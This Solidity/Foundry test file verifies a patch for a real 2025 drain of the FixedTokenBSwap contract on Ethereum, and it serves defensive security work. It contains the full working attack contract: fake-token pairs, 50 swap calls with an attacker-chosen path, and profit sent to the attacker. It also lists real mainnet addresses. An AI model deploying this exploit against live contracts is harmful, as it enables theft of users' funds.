// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "../interface.sol";

// Patch verification for the FixedTokenBSwap RTV drain (Ethereum, June 2025).
//
// The fix (patch/fix.diff): swap() requires path == [WETH, tokenB] instead of any path
// that ends in tokenB. The caller can no longer pick the payment token or the Uniswap
// pair that prices it. The patched runtime in patch/runtime/<address>.hex is the patched
// source (patch/src/FixedTokenBSwap.sol) compiled with the on-chain contract's exact
// compiler settings, the WETH immutable carried over; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2025-06-FixedTokenBSwap_exp --match-path test/FixedTokenBSwap_patch.sol -vv

address constant P_ATTACKER = 0x5FF8645BbC6c8B4390aA228A3e8bf08240F333b4;
address constant P_FIXED_TOKEN_B_SWAP = 0x746b3d7E9953cDaa8C4d4Fd3ee24fE133f459F32;
address constant P_RTV = 0x61e24Ce4efe61EB2efd6AC804445df65f8032955;
address constant P_FACTORY = 0x5C69bEe701ef814a2B6a3EDD4B1652CB9cc5aA6f;
address constant P_ROUTER = 0x7a250d5630B4cF539739dF2C5dAcb4c659F2488D;
address constant P_WETH = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;

interface IFixedTokenBSwapP {
    function swap(address[] calldata path, uint256 amountInMax) external;
    function getAmountIn(address[] calldata path) external view returns (uint256);
    function depositAddress() external view returns (address);
    function tokenBOut() external view returns (uint256);
}

interface ISyncPairP {
    function sync() external;
}

/// The attack from test/FixedTokenBSwap_exp.sol, unchanged (renamed so both files compile together).
contract PatchFixedTokenBSwapAttack {
    constructor(address payable profitReceiver) payable {
        address[] memory path = new address[](2);
        path[0] = P_WETH;
        path[1] = P_RTV;

        IUniswapV2Router(payable(P_ROUTER)).swapExactETHForTokens{value: msg.value}(
            0, path, address(this), block.timestamp
        );

        PatchFakeToken fakeToken = new PatchFakeToken();
        address fakePair = IUniswapV2Factory(P_FACTORY).createPair(address(fakeToken), P_RTV);

        IERC20(P_RTV).transfer(fakePair, IERC20(P_RTV).balanceOf(address(this)));
        ISyncPairP(fakePair).sync();

        for (uint256 i = 0; i < 50; i++) {
            new PatchFixedTokenBSwapSingleSwap(address(fakeToken), address(this));
        }

        IERC20(P_RTV).approve(P_ROUTER, type(uint256).max);
        path[0] = P_RTV;
        path[1] = P_WETH;
        IUniswapV2Router(payable(P_ROUTER)).swapExactTokensForETH(490 ether, 0, path, address(this), block.timestamp);

        IERC20(P_RTV).transfer(profitReceiver, IERC20(P_RTV).balanceOf(address(this)));
        profitReceiver.transfer(address(this).balance);
    }

    receive() external payable {}
}

contract PatchFixedTokenBSwapSingleSwap {
    constructor(address fakeToken, address receiver) {
        address[] memory path = new address[](2);
        path[0] = fakeToken;
        path[1] = P_RTV;

        IFixedTokenBSwapP(P_FIXED_TOKEN_B_SWAP).swap(path, type(uint256).max);
        IERC20(P_RTV).transfer(receiver, IERC20(P_RTV).balanceOf(address(this)));

        selfdestruct(payable(receiver));
    }
}

contract PatchFakeToken {
    function balanceOf(address) external pure returns (uint256) {
        return 100 ether;
    }

    function transfer(address, uint256) external pure returns (bool) {
        return true;
    }

    function transferFrom(address, address, uint256) external pure returns (bool) {
        return true;
    }

    function approve(address, uint256) external pure returns (bool) {
        return true;
    }
}

contract FixedTokenBSwapPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x746b3d7e9953cdaa8c4d4fd3ee24fe133f459f32.hex";
    IFixedTokenBSwapP constant SWAP = IFixedTokenBSwapP(P_FIXED_TOKEN_B_SWAP);
    uint256 constant SEED = 0.01 ether;
    // The fork state already has code at the attacker's next CREATE address (the original
    // test fails with CreateCollision there), so the attack contract is deployed with CREATE2.
    bytes32 constant ATTACK_SALT = keccak256("FixedTokenBSwap patch test");

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 22_710_987);
    }

    function _applyPatch() internal {
        vm.etch(P_FIXED_TOKEN_B_SWAP, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _rtv(address who) internal view returns (uint256) {
        return IERC20(P_RTV).balanceOf(who);
    }

    /// Control: on the original code the attack drains 500 RTV and nets the attacker ETH + 10 RTV.
    function test_vulnerable_exploitDrainsRtv() public {
        uint256 victimBefore = _rtv(P_FIXED_TOKEN_B_SWAP);
        vm.deal(P_ATTACKER, SEED);
        vm.prank(P_ATTACKER);
        new PatchFixedTokenBSwapAttack{salt: ATTACK_SALT, value: SEED}(payable(P_ATTACKER));

        uint256 drained = victimBefore - _rtv(P_FIXED_TOKEN_B_SWAP);
        emit log_named_decimal_uint("vulnerable: FixedTokenBSwap RTV before", victimBefore, 18);
        emit log_named_decimal_uint("vulnerable: RTV drained", drained, 18);
        emit log_named_decimal_uint("vulnerable: attacker ETH", P_ATTACKER.balance, 18);
        emit log_named_decimal_uint("vulnerable: attacker RTV", _rtv(P_ATTACKER), 18);
        assertEq(drained, 500 ether, "vulnerable contract should lose 500 RTV");
        assertGt(P_ATTACKER.balance, 0.4 ether, "attacker should net > 0.4 ETH");
        assertEq(_rtv(P_ATTACKER), 10 ether);
    }

    /// The patched contract: the same attack reverts on the first fake-token swap; nothing is drained.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 victimBefore = _rtv(P_FIXED_TOKEN_B_SWAP);
        vm.deal(P_ATTACKER, SEED);

        vm.prank(P_ATTACKER);
        vm.expectRevert(bytes("Invalid path"));
        new PatchFixedTokenBSwapAttack{salt: ATTACK_SALT, value: SEED}(payable(P_ATTACKER));

        emit log_named_decimal_uint("patched: FixedTokenBSwap RTV before", victimBefore, 18);
        emit log_named_decimal_uint("patched: FixedTokenBSwap RTV after", _rtv(P_FIXED_TOKEN_B_SWAP), 18);
        emit log_named_decimal_uint("patched: attacker RTV", _rtv(P_ATTACKER), 18);
        assertEq(_rtv(P_FIXED_TOKEN_B_SWAP), victimBefore, "no RTV may leave the contract");
        assertEq(_rtv(P_ATTACKER), 0, "attacker gets no RTV");
        assertEq(P_ATTACKER.balance, SEED, "attacker keeps only its seed (the reverted call refunds it)");
    }

    /// The patch keeps the sale working: an honest user pays the quoted WETH and gets 10 RTV.
    function test_patched_wethSwapStillWorks() public {
        _applyPatch();
        address user = makeAddr("user");
        address[] memory path = new address[](2);
        path[0] = P_WETH;
        path[1] = P_RTV;

        uint256 quote = SWAP.getAmountIn(path);
        assertGt(quote, 0);
        vm.deal(user, quote);
        vm.startPrank(user);
        IWETH(payable(P_WETH)).deposit{value: quote}();
        IERC20(P_WETH).approve(P_FIXED_TOKEN_B_SWAP, quote);

        address deposit = SWAP.depositAddress();
        uint256 depositWethBefore = IERC20(P_WETH).balanceOf(deposit);
        uint256 victimBefore = _rtv(P_FIXED_TOKEN_B_SWAP);
        SWAP.swap(path, quote);
        vm.stopPrank();

        emit log_named_decimal_uint("patched: WETH paid for 10 RTV", quote, 18);
        assertEq(_rtv(user), SWAP.tokenBOut(), "user receives 10 RTV");
        assertEq(IERC20(P_WETH).balanceOf(user), 0, "user paid the quote");
        assertEq(IERC20(P_WETH).balanceOf(deposit) - depositWethBefore, quote, "depositAddress received the WETH");
        assertEq(victimBefore - _rtv(P_FIXED_TOKEN_B_SWAP), 10 ether);
    }

    /// Paths the fix closes: an attacker-chosen input token, or a WETH path routed through another hop.
    function test_patched_otherPathsRejected() public {
        _applyPatch();
        PatchFakeToken fake = new PatchFakeToken();

        address[] memory direct = new address[](2);
        direct[0] = address(fake);
        direct[1] = P_RTV;
        vm.expectRevert(bytes("Invalid path"));
        SWAP.swap(direct, type(uint256).max);

        address[] memory multiHop = new address[](3);
        multiHop[0] = P_WETH;
        multiHop[1] = address(fake);
        multiHop[2] = P_RTV;
        vm.expectRevert(bytes("Invalid path"));
        SWAP.swap(multiHop, type(uint256).max);
    }
}
